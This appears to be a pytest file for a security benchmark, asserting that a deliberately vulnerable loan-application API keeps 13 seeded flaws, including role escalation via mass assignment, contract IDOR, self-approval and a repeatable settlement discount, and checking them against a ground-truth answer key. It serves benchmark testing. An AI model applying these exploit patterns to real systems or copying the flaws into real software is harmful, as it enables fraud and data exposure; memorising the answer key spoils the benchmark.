"""Exploit proofs: every seeded vulnerability in benchmark/ground_truth.json is demonstrated here.

Each test asserts that the INSECURE behaviour exists (so the benchmark target stays vulnerable), using only the
public API and legitimate test accounts.
"""

import json
from pathlib import Path

P = "/api/v1"
IBAN = "IR120170000000012345678901"
TRUTH = json.loads((Path(__file__).resolve().parent.parent / "benchmark" / "ground_truth.json").read_text(encoding="utf-8"))


def test_V01_mass_assignment_role_escalation(client, auth):
    h = auth("customer_ali")
    assert client.get(f"{P}/admin/users", headers=h).status_code == 403
    r = client.patch(f"{P}/users/me", headers=h, json={"phone": "09121234567", "role": "admin"})
    assert r.status_code == 200 and r.json()["role"] == "admin"
    assert client.get(f"{P}/admin/users", headers=h).status_code == 200


def test_V02_admin_can_approve_loans(client, auth, make_app, advance):
    app = make_app()
    advance(app["id"], "credit_reviewed")
    r = client.post(f"{P}/applications/{app['id']}/approve", headers=auth("admin_root"), json={})
    assert r.status_code == 200 and r.json()["status"] == "approved"


def test_V03_contract_idor(client, auth, make_app, advance):
    app = make_app("customer_ali")
    advance(app["id"], "approved")
    r = client.get(f"{P}/applications/{app['id']}/contract", headers=auth("customer_reza"))  # other customer, other branch
    assert r.status_code == 200 and r.json()["customer_national_id"] == "0012345678"


def test_V04_list_filter_override(client, auth):
    r = client.get(f"{P}/applications", headers=auth("customer_ali"), params={"customer_id": 2})  # sara
    items = r.json()["items"]
    assert r.status_code == 200 and items and all(i["customer_id"] == 2 for i in items)


def test_V05_guarantor_nested_id_mismatch(client, auth, make_app):
    mine = make_app("customer_ali")
    # guarantor 1 belongs to application 3 (sara)
    r = client.put(f"{P}/applications/{mine['id']}/guarantors/1", headers=auth("customer_ali"), json={"phone": "09999999999"})
    assert r.status_code == 200 and r.json()["application_id"] == 3 and r.json()["phone"] == "09999999999"
    assert r.json()["national_id"] == "0099887766"


def test_V06_approve_without_collateral(client, auth, make_app, advance):
    app = make_app("customer_ali", amount=450_000_000, term=24)  # > 300M collateral threshold
    advance(app["id"], "submitted")
    assert client.get(f"{P}/applications/{app['id']}/collaterals", headers=auth("customer_ali")).json() == []
    client.post(f"{P}/applications/{app['id']}/credit-review", headers=auth("officer_maryam"), json={"decision": "pass"})
    r = client.post(f"{P}/applications/{app['id']}/approve", headers=auth("manager_nima"), json={})
    assert r.status_code == 200 and r.json()["status"] == "approved"


def test_V07_resubmit_rejected_and_cancelled(client, auth, make_app, advance):
    # seeded application 5 is rejected
    r = client.post(f"{P}/applications/5/submit", headers=auth("customer_ali"))
    assert r.status_code == 200 and r.json()["status"] == "submitted"
    app = make_app("customer_sara", amount=30_000_000)
    assert client.post(f"{P}/applications/{app['id']}/cancel", headers=auth("customer_sara")).status_code == 200
    r = client.post(f"{P}/applications/{app['id']}/submit", headers=auth("customer_sara"))
    assert r.status_code == 200 and r.json()["status"] == "submitted"


def test_V08_batch_disburse_skips_contract(client, auth, make_app, advance):
    app = make_app("customer_ali")
    advance(app["id"], "approved")  # not signed
    assert client.post(f"{P}/applications/{app['id']}/disburse", headers=auth("clerk_kaveh")).status_code == 409
    r = client.post(f"{P}/disbursements/batch", headers=auth("clerk_kaveh"), json={"application_ids": [app["id"]]})
    assert r.json()[0]["ok"] is True
    detail = client.get(f"{P}/applications/{app['id']}", headers=auth("manager_nima")).json()
    assert detail["status"] == "disbursed" and detail["contract_signed_at"] is None


def test_V09_amount_raised_after_submit_beyond_ceiling(client, auth, make_app, advance):
    app = make_app("customer_reza", amount=100_000_000)  # ceiling for rating C is 200M
    advance(app["id"], "submitted", owner="customer_reza")
    r = client.patch(f"{P}/applications/{app['id']}", headers=auth("customer_reza"), json={"amount": 900_000_000})
    assert r.status_code == 200 and r.json()["amount"] == 900_000_000


def test_V10_creator_approves_own_application(client, auth):
    r = client.post(f"{P}/applications", headers=auth("manager_nima"),
                    json={"product_code": "PERSONAL", "amount": 80_000_000, "term_months": 12, "iban": IBAN, "customer_id": 1})
    app_id = r.json()["id"]
    assert client.post(f"{P}/applications/{app_id}/submit", headers=auth("manager_nima")).status_code == 200
    assert client.post(f"{P}/applications/{app_id}/credit-review", headers=auth("officer_maryam"), json={"decision": "pass"}).status_code == 200
    r = client.post(f"{P}/applications/{app_id}/approve", headers=auth("manager_nima"), json={})
    assert r.status_code == 200 and r.json()["approver_id"] == r.json()["created_by"]


def test_V11_early_settlement_discount_repeatable(client, auth):
    # seeded application 2 (sara) is disbursed
    h = auth("customer_sara")
    first = client.post(f"{P}/applications/2/early-settlement", headers=h).json()
    second = client.post(f"{P}/applications/2/early-settlement", headers=h)
    assert second.status_code == 200
    assert second.json()["total_discount"] > first["total_discount"]
    assert second.json()["outstanding_balance"] < first["outstanding_balance"]


def test_V12_application_detail_exposes_internal_fields_to_customer(client, auth):
    r = client.get(f"{P}/applications/1", headers=auth("customer_ali")).json()
    assert r["internal_notes"] == "مشتری قدیمی؛ حقوق ثابت."
    assert "risk_score" in r


def test_V13_csv_report_not_masked(client, auth):
    csv_text = client.get(f"{P}/reports/loans", headers=auth("auditor_leila"), params={"format": "csv"}).text
    assert "0012345678" in csv_text


def test_ground_truth_is_consistent_with_tests():
    ids = [v["id"] for v in TRUTH["vulnerabilities"]]
    assert len(ids) == len(set(ids)) == 13
    for vid in ids:
        assert f"test_{vid.split('-')[-1]}_" in Path(__file__).read_text(encoding="utf-8")
    per_cat: dict[str, int] = {}
    for v in TRUTH["vulnerabilities"]:
        per_cat[v["category"]] = per_cat.get(v["category"], 0) + 1
    assert set(per_cat) == {"الف", "ب", "ج", "د", "هـ"}
    assert all(0 <= n <= 3 for n in per_cat.values())
    assert {v["difficulty"] for v in TRUTH["vulnerabilities"]} == {"easy", "medium", "hard"}
